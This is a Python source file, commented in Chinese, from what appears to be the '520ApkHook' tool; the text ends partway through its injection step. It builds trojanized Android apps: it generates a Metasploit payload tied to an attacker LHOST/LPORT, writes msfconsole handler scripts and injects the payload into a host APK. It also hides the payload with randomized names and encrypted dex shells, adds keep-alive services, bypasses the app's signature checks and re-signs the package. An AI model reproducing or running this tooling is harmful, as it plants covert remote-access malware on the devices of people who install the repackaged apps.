#!/usr/bin/python3
# -*- coding: utf-8 -*-
"""520ApkHook 3.x 构建主流程（打包 / 注入 / 换壳 / 整备 / 签名 / 自检）。"""
import json
import os
import shutil
import sys
import time
from concurrent.futures import ThreadPoolExecutor, as_completed

from utils import config
from utils.ApkVerifier import Verify, PrintReport
from utils.ApkZipper import ApkZipper, DEFAULT_PAGE_ALIGN, safe_extract
from utils.CreateMsfDex import CreateMsfDex
from utils.ElfAlign import align_dir, PAGE_16K
from utils.EncryptFile import EncryptFile
from utils.InjectMsf2App import InjectMsf2App, InjectError
from utils.ManifestTools import (
    ReadInfo, Patch, Describe, ManifestError, NormalizeClassName,
)
from utils import MultiDex, Tools
from utils import FsSafe
from utils.ComponentTools import AddComponents, ComponentError
from utils.ProviderInject import BuildKeepAlive, BuildProvider, BuildPayloadLoader
from utils.Tools import ToolError

from . import Print, VERSION, CODENAME, AUTHOR, MAINTAINER
from . import features
from .texts import LOGO, MODES, MODE_HELP


# ==========================================================================
# 小工具
# ==========================================================================
def SafeExtractApk(apkpath, destdir):
    """解包 APK，拒绝绝对路径/../ 穿越条目（防止恶意 zip）。"""
    try:
        return safe_extract(apkpath, destdir)
    except RuntimeError as exc:
        raise ToolError(str(exc)) from exc


def BuildHandlerRc(msfpayload, lhost, lport, path, append=False):
    """生成 msfconsole 直接可用的 handler 脚本。

    append=True 时不覆盖文件，而是再追加一段（--lhost2/--lport2 备用 handler），
    每段都以 `use exploit/multi/handler` 开头，msfconsole -r 会顺序执行。
    """
    lines = [
        'use exploit/multi/handler',
        f'set PAYLOAD {msfpayload}',
        f'set LHOST {lhost}',
        f'set LPORT {lport}',
        'set ExitOnSession false',
        'exploit -j',
        '',
    ]
    os.makedirs(os.path.dirname(path) or '.', exist_ok=True)
    mode = 'a' if append else 'w'
    with open(path, mode, encoding='utf-8', newline='\n') as fp:
        if append:
            fp.write('\n')
        fp.write('\n'.join(lines))
    return path


def DexSlots(apkdir):
    """按 slot 升序返回 dex 的绝对路径列表。"""
    return [os.path.join(apkdir, name) for _slot, name in MultiDex.scan(apkdir)]


def DetectAbis(apkdir):
    """APK 内 lib/ 下实际存在的 ABI 目录。"""
    libdir = os.path.join(apkdir, 'lib')
    if not os.path.isdir(libdir):
        return []
    return [d for d in sorted(os.listdir(libdir))
            if os.path.isdir(os.path.join(libdir, d))]


def DirTree(path, depth=3, prefix=''):
    lines = []
    try:
        entries = sorted(os.listdir(path))
    except OSError:
        return lines
    for i, name in enumerate(entries):
        full = os.path.join(path, name)
        last = i == len(entries) - 1
        lines.append(f"{prefix}{'└── ' if last else '├── '}{name}")
        if os.path.isdir(full) and depth > 1:
            lines += DirTree(full, depth - 1, prefix + ('    ' if last else '│   '))
    return lines



# ==========================================================================
# 主流程
# ==========================================================================
class Hooker:
    def __init__(self, args):
        self.Args = args
        self.Options = dict(config.OPTIONS)
        self.Jobs = max(1, int(getattr(args, 'jobs', 0) or 0)) if getattr(args, 'jobs', 0) \
            else min(4, os.cpu_count() or 1)
        self.DryRun = bool(getattr(args, 'dry_run', False))
        # ---- 模式开关（所有步骤只看这几个布尔，不再散落 mode 判断）----
        mode = args.mode
        self.WantPayload = mode in (1, 2, 5, 6)  # 需要生成并注入 payload
        self.WantShell = mode in (1, 3)         # 换壳（Application 委派 + dex 加密）
        # 宿主 dex 是否 AES 加密：只有壳把它塞进 assets 才需要加密，
        # 而壳要把 assets 解密后的 dex 注入进程，只能靠隐藏 API
        # （DexPathList.makePathElements / dexElements）。Android 10 起隐藏 API
        # 全量 deny，真机上这条路必然失败 → 宿主类找不到直接闪退。
        # 3.0 起默认「明文 classesN.dex」（ART 自己加载，任何版本都成立），
        # 需要静态分析防护时显式 --encrypt-dex（仅 Android 9 及以下可用）。
        self.EncryptDex = mode in (1, 3) and bool(getattr(args, 'encrypt_dex', False))
        self.RebuildAppDex = False              # 宿主 dex 一律逐字节保留
        self.ProviderMode = mode in (2, 5, 6)      # 用 ContentProvider 起 payload
        self.EncryptPayload = mode == 6         # payload 加密进 assets（内存 dex 加载）
        self.BuildOnly = mode == 4              # 只整备
        self.Report = {
            'tool': f'520ApkHook {VERSION} ({CODENAME})',
            'author': AUTHOR,
            'maintainer': MAINTAINER,
            'project': config.PROJECT_URL,
            'upstream': config.UPSTREAM_URL,
            'license': config.LICENSE_NAME,
            'copyright': config.COPYRIGHT,
            'python': sys.version.split()[0],
            'started_at': time.strftime('%Y-%m-%d %H:%M:%S'),
            'mode': args.mode,
            'mode_name': MODES.get(args.mode, '?'),
            'jobs': self.Jobs,
            'dry_run': self.DryRun,
            'input': os.path.abspath(args.normal_apk),
            'steps': [],
            'warnings': [],
            'errors': [],
        }
        self.Paths = {
            'work': Tools.resolve(self.Options['TestDir']),
            'apkdir': Tools.resolve(self.Options['TestDirUnZipApkPath']),
            'smali': Tools.resolve(self.Options['TestDirAppUnSmaliPath']),
            'msf_smali': Tools.resolve(self.Options['TestDirMsfUnSmaliPath']),
            'payload_smali': Tools.resolve(self.Options['TestDirPayloadSmaliPath']),
            'wrapper_smali': Tools.resolve('WorkDir/dexfile/wrapper'),
            'host_orig': Tools.resolve('WorkDir/dexfile/host_orig'),
            'built': Tools.resolve('WorkDir/dexfile/built'),
            'out_apk': Tools.resolve(args.output or self.Options['ZipFinishApk']),
            'report': Tools.resolve(self.Options['ReportFile']),
            'handler': Tools.resolve(self.Options['MsfHandler']),
        }
        self.ManifestInfo = None
        self.PayloadVars = None
        self.ProviderInfo = None
        self.KeepInfo = None
        self.StrictCompat = bool(getattr(args, 'strict_compat', False))
        # 模式 1/2 会往宿主 dex 里插指令（模式 1 是加密后再插，模式 3 不注入）。
        # 只反编译/回编译「被插指令的那一个 dex」，其余 dex 逐字节保留：
        # 整包 baksmali→smali 会改掉 ktor 之类库的 class/interface 元信息，
        # 真机上表现为 IncompatibleClassChangeError: Found interface ... but class was expected。
        self.NeedAppSmali = False
        self.TargetDexName = None
        self.PayloadLoaderInfo = None
        self.Injected = None
        self.DexBuilt = []       # [(kind, path)] kind in ('app','payload')
        self.Timings = []
        self.LogPath = None

        # ---- 3.0 特性开关（全部走 CLI，缺省值 = v2 行为）----
        self.Stealth = bool(getattr(args, 'stealth', False))
        self.StealthPlan = features.stealth.Plan(getattr(args, 'seed', None)) \
            if self.Stealth else None
        self.KeepAliveLevel = getattr(args, 'keepalive', 'service') or 'service'
        self.HiddenApi = getattr(args, 'hiddenapi', 'auto') or 'auto'
        self.SigBypass = bool(getattr(args, 'sig_bypass', False))
        self.ScanSig = not bool(getattr(args, 'no_scan', False))
        self.CertProfile = getattr(args, 'cert_profile', None)
        self.SplitKind = getattr(args, 'split', None)
        self.Keystore = None
        self.LoaderStrategy = 'memory'   # memory=InMemoryDexClassLoader / disk=DexClassLoader
        self.SigScanInfo = None
        self.SigHookInfo = None
        self.EntryInfo = None
        self.SplitInfo = None
        self.SplitHost = None
        self.ComponentInfo = None
        self.Report['features'] = {
            'stealth': self.Stealth,
            'keepalive': self.KeepAliveLevel,
            'hiddenapi': self.HiddenApi,
            'sig_bypass': self.SigBypass,
            'sig_scan': self.ScanSig,
            'cert_profile': self.CertProfile or 'legacy',
            'split': self.SplitKind,
        }
        self.SetupOutputStreams()

    # ------------------------------------------------------------- 基础设施
    def SetupOutputStreams(self):
        """--log 把每条输出同时落盘；--quiet 只保留成功/错误行。"""
        logpath = getattr(self.Args, 'log', None)
        if logpath:
            path = os.path.abspath(logpath)
            os.makedirs(os.path.dirname(path) or '.', exist_ok=True)
            fp = open(path, 'w', encoding='utf-8')
            self.LogPath = path

            def wrap(func, stream=fp):
                def inner(text, *a, **kw):
                    try:
                        stream.write(f'[{time.strftime("%H:%M:%S")}] '
                                     f'{str(text).replace(chr(10), " ")}\n')
                        stream.flush()
                    except Exception:  # noqa: BLE001
                        pass
                    return func(text, *a, **kw)
                return inner

            for name in ('PrintInfo', 'PrintSuccess', 'PrintError', 'PrintRule',
                         'PrintStatus', 'PrintInput', 'PrintLogo'):
                if hasattr(Print, name):
                    setattr(Print, name, wrap(getattr(Print, name)))

        if getattr(self.Args, 'quiet', False):
            Print.PrintInfo = lambda *a, **kw: None

    def Parallel(self, func, items):
        """按 --jobs 并发执行 func(item)，保持输入顺序返回结果。

        并发只用于互相独立的子进程（baksmali/smali/加密），任何异常都会被
        收集后按原顺序抛出，避免出现"部分成功"的糊涂账。
        """
        items = list(items)
        if self.Jobs <= 1 or len(items) <= 1:
            return [func(item) for item in items]
        results = [None] * len(items)
        errors = [None] * len(items)
        with ThreadPoolExecutor(max_workers=min(self.Jobs, len(items))) as pool:
            futures = {pool.submit(func, item): i for i, item in enumerate(items)}
            for future in as_completed(futures):
                index = futures[future]
                try:
                    results[index] = future.result()
                except Exception as exc:  # noqa: BLE001
                    errors[index] = exc
        for exc in errors:
            if exc is not None:
                raise exc
        return results

    def Step(self, title, func, *a, **kw):
        Print.PrintInfo(f'[+] {title}')
        started = time.time()
        result = func(*a, **kw)
        cost = time.time() - started
        self.Timings.append({'step': title, 'seconds': round(cost, 2)})
        self.Report['steps'].append({'step': title, 'seconds': round(cost, 2),
                                     'ok': True})
        Print.PrintSuccess(f'    ok ({cost:.1f}s)')
        return result

    def Fail(self, message, exc=None):
        text = message if exc is None else f'{message}: {exc}'
        Print.PrintError(f'[-] {text}')
        self.Report['errors'].append(text)
        self.Report['steps'].append({'step': 'error', 'message': text, 'ok': False})
        self.WriteReport()
        raise SystemExit(1)

    # ------------------------------------------------------------ 3.0 小工具
    def AssetRoot(self):
        """assets 下壳读的子目录名（--stealth 时随机）。"""
        if self.StealthPlan:
            return features.stealth.AssetDirName(self.StealthPlan)
        return 'apkhook'

    def KeepAlive(self, gen_root):
        """按 --keepalive 生成保活组件。

        level=none 时什么都不加（壳在 meta-data 里找不到保活类就不启服务）。
        v2.2 及更早的 ProviderInject 没有 level 参数，这里做一次兼容降级，
        保证纯命令行模式在任何 utils 版本上都不会炸。
        """
        if self.KeepAliveLevel == 'none':
            Print.PrintInfo('    保活组件: 已关闭（--keepalive none）')
            self.Report['keepalive'] = {'level': 'none', 'components': {}}
            return {'class': '', 'descriptor': '', 'level': 'none',
                    'components': {}}
        try:
            built = BuildKeepAlive(gen_root, self.PayloadVars,
                                   seed=self.Args.seed,
                                   level=self.KeepAliveLevel)
        except TypeError:
            self.Report['warnings'].append(
                '当前 utils.ProviderInject 不支持 --keepalive 分级，退回基础保活')
            built = BuildKeepAlive(gen_root, self.PayloadVars, seed=self.Args.seed)
        built = dict(built or {})
        built.setdefault('level', self.KeepAliveLevel)
        # 兼容老生成器：只返回 {'class': '...'} 时补成 ManifestSpec 认识的 'service' 键
        if built.get('class') and not built.get('service'):
            built['service'] = built['class']
        self.KeepInfo = built
        services, receivers = features.keepalive.ManifestSpec(
            built, self.KeepAliveLevel)
        self.Report['keepalive'] = {
            'level': self.KeepAliveLevel,
            'components': {k: v for k, v in built.items()
                           if isinstance(v, str)},
            'services': [s['name'] for s in services],
            'receivers': [r['name'] for r in receivers],
        }
        label = built.get('class') or '（壳内建）'
        Print.PrintInfo(f'    保活: {label}（level={self.KeepAliveLevel}）')
        return built

    def HiddenApiInfo(self, needed=None):
        info = self.ManifestInfo or {}
        resolved = features.hiddenapi.Resolve(
            self.HiddenApi,
            min_sdk=int(self.Args.min_sdk or info.get('min_sdk') or 0),
            target_sdk=int(self.Args.target_sdk or info.get('target_sdk') or 0),
            mode=self.Args.mode,
        )
        if needed is False:
            # 宿主 dex 明文（3.x 默认）时壳不需要任何隐藏 API 豁免：
            # 写 off 让壳跳过反射，避免 ART 每次启动都打
            # "Accessing hidden method … denied" 的噪声（也会误导 --doctor）。
            resolved['meta'] = dict(resolved.get('meta') or {})
            resolved['meta']['apkhook_hiddenapi'] = 'off'
            resolved['notes'] = list(resolved.get('notes') or []) + [
                '宿主 dex 明文，壳不申请隐藏 API 豁免（避免 ART denied 噪声）']
        self.Report['hiddenapi'] = {
            'choice': self.HiddenApi,
            'strategy': resolved['strategy'],
            'ladder': features.hiddenapi.ShellLadder(resolved['strategy']),
            'meta': resolved['meta'],
            'notes': resolved['notes'],
        }
        for note in resolved['notes']:
            self.Report['warnings'].append(note)
            Print.PrintInfo(f'    ! {note}')
        return resolved

    # ------------------------------------------------------- 3.0 签名校验相关
    def StealthLabel(self):
        """--stealth 用原 App 的显示名做通知文案（资源引用就先不动）。"""
        label = (self.ManifestInfo or {}).get('label')
        if label and not str(label).startswith('@'):
            return str(label)
        return None

    def EntryRoot(self):
        """入口类/sig-hook 写进哪个 smali 根目录（必须编进**明文** dex）。"""
        if self.WantShell or self.EncryptPayload:
            return self.Paths['wrapper_smali']
        return self.Paths['payload_smali']

    def EntryParent(self):
        """入口类的父类：模式 1/3 是壳真身，其余是宿主自己的 Application。"""
        if self.WantShell:
            return self.Options['SteadyLauncherActivity']
        return NormalizeClassName(
            self.ManifestInfo['package'],
            self.ManifestInfo['application']) or 'android.app.Application'

    def ScanSignature(self):
        """静态扫描宿主的签名校验点（只读，不改任何文件）。"""
        if not (self.ScanSig or self.SigBypass):
            return None
        info = features.sigscan(self.Paths['apkdir'], java=self.JavaPath)
        self.SigScanInfo = info
        self.Report['sigscan'] = {
            'ok': info.get('ok'),
            'reason': info.get('reason'),
            'count': info.get('count', len(info.get('sites') or [])),
            'sites': info.get('sites') or [],
            'expected_digests': info.get('expected_digests') or {},
            'notes': info.get('notes') or [],
        }
        if info.get('ok'):
            count = self.Report['sigscan']['count']
            if count:
                Print.PrintInfo(f'    发现签名校验点: {count} 处')
                for site in (info.get('sites') or [])[:5]:
                    where = site.get('class') or site.get('file') or '?'
                    Print.PrintInfo(f"      - {where} ({site.get('kind', '?')})")
            else:
                Print.PrintInfo('    未发现明显的签名校验点')
        else:
            Print.PrintInfo(f"    ! 签名扫描跳过: {info.get('reason')}")
        return info

    def BuildSignatureHook(self):
        """注入运行时签名改写（PackageInfo.signatures / MessageDigest 两路）。"""
        if not self.SigBypass:
            return None
        root = self.EntryRoot()
        os.makedirs(root, exist_ok=True)
        scan = self.SigScanInfo or {}
        info = features.sigbypass(
            root, self.PayloadVars, seed=self.Args.seed,
            expected=scan.get('expected_digests') or {},
            cert_sha256=(scan.get('expected_digests') or {}).get('apk'),
            strategy='auto',
        )
        self.SigHookInfo = info
        if not info.get('ok'):
            self.Report['warnings'].append(
                f"签名改写未生成: {info.get('reason')}")
            Print.PrintInfo(f"    ! 签名改写未生成: {info.get('reason')}")
            return None
        self.Report['sigbypass'] = {
            'ok': True,
            'class': info.get('class'),
            'descriptor': info.get('descriptor'),
            'strategy': info.get('strategy'),
            'patched': info.get('patched'),
        }
        Print.PrintInfo(f"    签名改写: {info.get('class')} "
                        f"({info.get('strategy')})")
        return info

    def BuildEntry(self):
        """按需生成 Application 入口类（--stealth / --sig-bypass 才需要）。"""
        pre = []
        hook = self.SigHookInfo
        if hook and hook.get('ok'):
            desc = hook.get('pre_call')
            if not desc:
                method = hook.get('method') or 'install'
                desc = f"{hook['descriptor']}->{method}()V"
            pre.append(desc)
        if not features.appentry.NeedsEntry(pre, bool(self.Stealth)):
            self.Report['entry'] = {'needed': False}
            return None
        root = self.EntryRoot()
        os.makedirs(root, exist_ok=True)
        cls = features.entry_class(self.StealthPlan)
        parent = self.EntryParent()
        notes = (['签名改写先于 super.onCreate()'] if pre else []) + \
                (['--stealth 随机入口类'] if self.Stealth else [])
        info = features.appentry.EnsureEntry(root, cls, parent=parent,
                                             pre_calls=pre, notes=notes)
        self.EntryInfo = info
        self.Report['entry'] = {'needed': True, 'class': info['class'],
                                'parent': parent, 'pre_calls': pre,
                                'smali': os.path.relpath(info['smali'], self.Paths['work'])}
        if isinstance(self.Report.get('sigbypass'), dict):
            self.Report['sigbypass']['entry_class'] = info['class']
        Print.PrintInfo(f"    入口类: {info['class']} extends {parent}")
        return info

    # ------------------------------------------------------- 3.0 证书 / 拆分包
    def PrepareSigning(self):
        """按 --cert-profile 准备签名证书（legacy 直接用 libs/520.keystore）。"""
        profile = self.CertProfile or 'legacy'
        if profile == 'legacy':
            self.Keystore = {
                'profile': 'legacy',
                'path': Tools.resolve(self.Options['Keystorefile']),
                'store_pass': self.Options['KeystorePass'],
                'key_pass': self.Options['KeyPass'],
            }
            return self.Keystore
        if profile == 'self':
            self.Keystore = {
                'profile': 'self',
                'path': os.path.abspath(self.Args.keystore
                                        or Tools.resolve(self.Options['Keystorefile'])),
                'store_pass': self.Args.ks_pass or self.Options['KeystorePass'],
                'key_pass': self.Args.key_pass or self.Options['KeyPass'],
            }
            return self.Keystore
        # 带 --seed 时把证书缓存到用户目录：同一 seed 重复构建必须重量相同，
        # 否则每次 keytool 都生成新 keypair、notBefore 也跟着变，A/B 对比没法做。
        seed = self.Args.seed
        if seed:
            safe = ''.join(ch if ch.isalnum() or ch in '-_.' else '_'
                           for ch in str(seed))[:40]
            cache = os.path.join(os.path.expanduser('~'), '.520apkhook', 'keystore')
            os.makedirs(cache, exist_ok=True)
            out = os.path.join(cache, f'apkhook-{profile}-{safe}.keystore')
        else:
            out = os.path.join(self.Paths['work'], 'keystore',
                               f'apkhook-{profile}.keystore')
        info = features.keystore_ensure(path=out, profile=profile,
                                        seed=self.Args.seed)
        if not info.get('ok'):
            self.Report['warnings'].append(
                f"随机证书生成失败，退回 libs/520.keystore: {info.get('reason')}")
            Print.PrintInfo(f"    ! 随机证书生成失败，退回内置证书: {info.get('reason')}")
            return self._LegacyKeystore()
        info = dict(info)
        info.setdefault('profile', profile)
        self.Keystore = info
        self.Report['keystore'] = {
            'profile': profile,
            'path': info.get('path'),
            'sha256': info.get('sha256'),
            'dn': info.get('dn'),
            'valid_days': info.get('valid_days'),
        }
        Print.PrintInfo(f"    签名证书: {profile} -> {os.path.basename(info['path'])}")
        return info

    def _LegacyKeystore(self):
        self.Keystore = {
            'profile': 'legacy',
            'path': Tools.resolve(self.Options['Keystorefile']),
            'store_pass': self.Options['KeystorePass'],
            'key_pass': self.Options['KeyPass'],
        }
        return self.Keystore

    def EmitSplits(self):
        """--split：额外输出按 ABI/密度拆分的包 + install-multiple 脚本。"""
        if not self.SplitKind:
            return None
        outdir = os.path.join(os.path.dirname(self.Paths['out_apk']),
                              'splits')
        host_kind = (self.SplitInfo or {}).get('kind')
        if not host_kind:
            host_kind = (features.splits_detect(self.Args.normal_apk) or {}).get('kind')
        if host_kind == 'apk' and self.SplitKind == 'abi':
            # 宿主本身就是整包：没有 split_config 可合，改成「按 ABI 出多个变体」
            return self.EmitAbiVariants(outdir)
        info = features.splits_write(
            self.Paths['apkdir'], outdir,
            abis=[self.Args.abi] if self.Args.abi else None,
            page_align=int(self.Args.page_align or DEFAULT_PAGE_ALIGN))
        self.SplitInfo = info
        self.Report['splits'] = {
            'ok': info.get('ok'),
            'kind': self.SplitKind,
            'outdir': outdir,
            'files': [os.path.basename(p) for p in info.get('files') or []],
            'script': info.get('script'),
            'reason': info.get('reason'),
        }
        if info.get('ok'):
            Print.PrintInfo(f"    拆分包: {len(info.get('files') or [])} 个 -> {outdir}")
            if info.get('script'):
                Print.PrintInfo(f"    安装脚本: {os.path.basename(info['script'])}")
        else:
            self.Report['warnings'].append(f"拆分包未生成: {info.get('reason')}")
            Print.PrintInfo(f"    ! 拆分包未生成: {info.get('reason')}")
        return info

    def EmitAbiVariants(self, outdir):
        """宿主是整包时的 ``--split abi``：按 ``lib/<abi>/`` 剔重生成多个完整包。

        每个变体都是自洽 APK（含全部 dex/资源，只少了别的架构的 so），因此
        用普通 ``adb install`` 即可，不需要 install-multiple。
        """
        from utils.AbiSplit import Split as SplitAbi  # 局部导入，避免循环依赖
        info = SplitAbi(self.Paths['out_apk'], outdir,
                        abis=[self.Args.abi] if self.Args.abi else None)
        signed = []
        if info.get('ok') and not self.Args.no_sign:
            ks = self.Keystore or {}
            keystore = (ks.get('path') or self.Args.keystore
                        or Tools.resolve(self.Options['Keystorefile']))
            for item in info['variants']:
                Tools.apksigner_sign(
                    item['path'], keystore,
                    ks.get('store_pass') or self.Args.ks_pass or self.Options['KeystorePass'],
                    ks.get('key_pass') or self.Args.key_pass or self.Options['KeyPass'],
                    min_sdk=self.ManifestInfo['min_sdk'] or 21,
                    v1=self.Args.v1, v2=self.Args.v2, v3=self.Args.v3,
                    java=self.JavaPath)
                signed.append(os.path.basename(item['path']))
            Print.PrintInfo(f"    已按同一证书签名 {len(signed)} 个 ABI 变体")
        self.SplitInfo = info
        self.Report['splits'] = {
            'ok': info.get('ok'),
            'kind': 'abi-variants',
            'outdir': outdir,
            'abis': info.get('abis'),
            'files': [v['name'] for v in info.get('variants') or []],
            'signed': signed,
            'script': info.get('script'),
            'reason': info.get('reason'),
        }
        if info.get('ok'):
            Print.PrintInfo(f"    ABI 变体: {len(info['variants'])} 个 -> {outdir}\\apk")
            for item in info['variants']:
                Print.PrintInfo(f"      {item['name']}  ({item['size'] / 1048576.0:.2f} MB)")
        else:
            reason = info.get('reason')
            hint = {'no-native-libs': '产物里没有 lib/<abi>/，本来就是单包，无需拆分',
                    'abi-not-found': '指定的 --abi 不在产物里'}.get(reason, reason)
            self.Report['warnings'].append(f'按 ABI 分包未生成: {hint}')
            Print.PrintInfo(f'    ! 按 ABI 分包未生成: {hint}')
        return info

    # ------------------------------------------------------------------ 环境
    def CheckEnvironment(self):
        problems = []
        java = Tools.which_java(self.Args.java)
        self.JavaPath = java
        self.Report['java'] = java
        for name in ('baksmali.jar', 'smali.jar', 'apksigner.jar'):
            path = Tools.jar(name)
            size = os.path.getsize(path)
            if size < 1024:
                problems.append(f'{path} 看起来不是有效 jar（{size} B）')
        resources = ['SteadyDexFile', 'SteadyLibFile']
        if not getattr(self.Args, 'payload_file', None):
            resources.append('MsfBaseDexFile')
        # 随机/play 证书是构建时现生成的，不要求 libs/520.keystore 存在
        if (self.CertProfile or 'legacy') in ('legacy', 'self'):
            resources.append('Keystorefile')
        for key in resources:
            path = Tools.resolve(self.Options[key])
            if not os.path.exists(path):
                problems.append(f'缺少资源: {path}')
        payload_file = getattr(self.Args, 'payload_file', None)
        if payload_file and not os.path.isfile(payload_file):
            problems.append(f'自定义 payload 不存在: {payload_file}')
        libdir = Tools.resolve(self.Options['SteadyLibFile'])
        for abi in ('arm64-v8a', 'armeabi-v7a', 'x86', 'x86_64'):
            so = os.path.join(libdir, abi, 'libsteady-lib.so')
            if not os.path.isfile(so):
                problems.append(f'缺少壳库: {so}')
        if not os.path.isfile(self.Args.normal_apk):
            problems.append(f'目标 APK 不存在: {self.Args.normal_apk}')
        if problems:
            self.Fail('环境检查未通过:\n  - ' + '\n  - '.join(problems))
        Print.PrintSuccess(f'    java={java}')
        return True

    # ------------------------------------------------------------------ 准备
    def Prepare(self):
        work = self.Paths['work']
        if os.path.isdir(work) and not self.Args.keep_workdir:
            shutil.rmtree(work, ignore_errors=True)
        for key in ('work', 'apkdir', 'smali', 'msf_smali', 'payload_smali', 'wrapper_smali', 'built'):
            os.makedirs(self.Paths[key], exist_ok=True)

        host_kind = (features.splits_detect(self.Args.normal_apk) or {}).get('kind')
        if host_kind in ('apks', 'xapk'):
            merged = features.splits_prepare(
                self.Args.normal_apk,
                os.path.join(work, 'merged'), sign=False)
            if not merged.get('ok'):
                self.Fail(f"拆分包合并失败: {merged.get('reason')}")
            self.Paths['apkdir'] = merged['merged_dir']
            self.SplitHost = merged
            Print.PrintInfo(
                f"    拆分包宿主: {host_kind}，合并后 abis={merged.get('abis')} "
                f"density={merged.get('density')} -> {merged['merged_dir']}")
            extracted = {'files': sum(len(f) for _, _, f in os.walk(merged['merged_dir'])),
                         'collisions': 0}
        else:
            extracted = SafeExtractApk(self.Args.normal_apk, self.Paths['apkdir'])
        count = extracted['files']
        self.Report['entries'] = count
        self.Report['entries_case_collisions'] = extracted['collisions']
        if extracted['collisions']:
            Print.PrintInfo(
                f'    大小写冲突条目: {extracted["collisions"]} 个'
                '（已隔离到 _apkhook_dup/，打包时还原原文件名）')
        manifest = os.path.join(self.Paths['apkdir'], 'AndroidManifest.xml')
        if not os.path.isfile(manifest):
            self.Fail('APK 内没有 AndroidManifest.xml，不是有效 APK')
        self.ManifestInfo = ReadInfo(manifest)
        _pkg = self.ManifestInfo['package']
        self.Report['manifest_original'] = {
            'package': _pkg,
            'application': NormalizeClassName(_pkg, self.ManifestInfo['application']),
            'launcher_activity': NormalizeClassName(_pkg, self.ManifestInfo['launcher_activity']),
            'target_sdk': self.ManifestInfo['target_sdk'],
            'min_sdk': self.ManifestInfo['min_sdk'],
            'extract_native_libs': self.ManifestInfo['extract_native_libs'],
            'permission_count': len(self.ManifestInfo['permissions']),
            'dexes': [os.path.basename(p) for p in DexSlots(self.Paths['apkdir'])],
            'abis': DetectAbis(self.Paths['apkdir']),
        }
        Print.PrintInfo('    ' + Describe(self.ManifestInfo).replace('\n', '\n    '))

        slots = DexSlots(self.Paths['apkdir'])
        if not slots:
            self.Fail('APK 内没有任何 dex 文件')
        bad = [p for p in slots if not MultiDex.is_dex(p)]
        if bad:
            self.Fail('以下 dex 头部非法（可能已被加固/加密），请先原样脱壳再注入:\n  '
                      + '\n  '.join(os.path.basename(p) for p in bad))
        return count

    # ------------------------------------------------------------------ msf
    def BuildMsf(self):
        if not self.WantPayload:
            Print.PrintInfo(f'    模式 {self.Args.mode} 不注入 payload，跳过')
            return None
        dexfile = Tools.resolve(self.Options['MsfBuildDexFile'])
        os.makedirs(os.path.dirname(dexfile), exist_ok=True)
        payload_file = getattr(self.Args, 'payload_file', None)
        if payload_file:
            # --payload-file：直接用现成 dex，跳过 msfvenom 那一步。
            # 仍然要求它是 msf stage 结构（com/metasploit/stage），因为后面的
            # 随机化按这个目录定位；别的自定义 dex 请走 --payload 之外的注入方式。
            shutil.copyfile(payload_file, dexfile)
            Print.PrintInfo(f'    使用自定义 payload: {payload_file}')
            self.Report['payload_source'] = 'file'
        else:
            CreateMsfDex(
                self.Args.payload, self.Args.lhost, str(self.Args.lport), self.Options
            ).Generate()
        if not os.path.isfile(dexfile):
            self.Fail(f'payload dex 生成失败: {dexfile}')
        BuildHandlerRc(self.Args.payload, self.Args.lhost, self.Args.lport,
                      self.Paths['handler'])
        lhost2 = getattr(self.Args, 'lhost2', None)
        lport2 = getattr(self.Args, 'lport2', None)
        if lhost2 and lport2:
            # 第二 handler：同一个 rc 再写一段，msfconsole -r 会同时起两个 listener
            BuildHandlerRc(self.Args.payload, lhost2, lport2, self.Paths['handler'],
                           append=True)
            Print.PrintInfo(f'    第二 handler: {lhost2}:{lport2}')
        self.Report['payload'] = {
            'payload': self.Args.payload,
            'lhost': self.Args.lhost,
            'lport': self.Args.lport,
            'lhost2': lhost2,
            'lport2': lport2,
            'dex': os.path.basename(dexfile),
            'handler': self.Paths['handler'],
        }
        return dexfile

    # ---------------------------------------------------------------- 反编译
    def Disassemble(self):
        if not self.NeedAppSmali:
            Print.PrintInfo(f'    模式 {self.Args.mode} 不改宿主 dex：跳过反编译'
                            '（宿主 dex 逐字节保留）')
            self.Report['app_dex_untouched'] = True
            return []
        apkdir = self.Paths['apkdir']
        pkg = self.ManifestInfo['package']
        names = [NormalizeClassName(pkg, self.ManifestInfo.get('application')),
                 NormalizeClassName(pkg, self.ManifestInfo.get('launcher_activity'))]

        # 先在 dex 里按类描述符定位要改的那一个：9 个 dex 的包没必要全反编译，
        # 反编译/回编译次数越多，静态改坏元信息的风险越大。
        target = None
        for cls in [n for n in names if n]:
            desc = ('L' + cls.replace('.', '/') + ';').encode()
            for _slot, dexname in MultiDex.scan(apkdir):
                data = FsSafe.read_bytes(os.path.join(apkdir, dexname))
                if desc in data:
                    target = dexname
                    break
            if target:
                break
        if not target:
            raise ToolError('在 dex 里找不到 Application / 启动 Activity 的类定义，'
                            '无法定位注入点')

        self.TargetDexName = target
        self.Report['app_dex_target'] = target
        stem = os.path.splitext(target)[0]
        outdir = os.path.join(self.Paths['smali'], stem)
        Tools.dex2smali(os.path.join(apkdir, target), outdir, java=self.JavaPath)
        count = sum(len(files) for _d, _s, files in os.walk(outdir))
        Print.PrintInfo(f'    只反编译 {target}（宿主其余 dex 逐字节保留），'
                        f'小文件 {count} 个')
        return [outdir]

    # ------------------------------------------------------------------ 注入
    def InjectPayload(self):
        if not self.WantPayload:
            Print.PrintInfo(f'    模式 {self.Args.mode} 不注入 payload，跳过')
            return None
        if not (self.Args.lhost and self.Args.lport):
            self.Fail(f'模式 {self.Args.mode} 需要 --lhost/--lport')

        msfdex = Tools.resolve(self.Options['MsfBuildDexFile'])
        Tools.dex2smali(msfdex, self.Paths['msf_smali'], java=self.JavaPath)

        injector = InjectMsf2App(self.Options)
        self.PayloadVars = injector.RandomizeMsfSmali(
            self.Paths['msf_smali'], seed=self.Args.seed)

        # payload 单独一个 dex：避免把宿主 dex 撑爆 64K 方法数
        payload_root = self.Paths['payload_smali']
        os.makedirs(payload_root, exist_ok=True)
        injector.InstallPayload(self.Paths['msf_smali'], payload_root, self.PayloadVars)

        if self.ProviderMode:
            return self.InjectViaProvider(payload_root)

        if not self.NeedAppSmali:
            # 模式 1：宿主 dex 一个字节都不动，payload 由壳 reflect 启动
            # （meta-data apkhook_payload 在 PatchManifest 里写入）。
            # 后台保活：保活服务必须能被系统实例化，所以编进**明文** wrapper dex。
            wrap_root = self.Paths['wrapper_smali']
            os.makedirs(wrap_root, exist_ok=True)
            keep = self.KeepAlive(wrap_root)
            self.Report['keepalive_service'] = keep.get('class') or ''
            self.Report['inject'] = {
                'strategy': 'shell-reflect',
                'payload_descriptor': self.PayloadVars['descriptor'],
                'guard_descriptor': self.PayloadVars.get('guard_descriptor'),
                'host_dex_modified': False,
                'started_by': 'com.sakuqi.steady.SteadyApplication',
            }
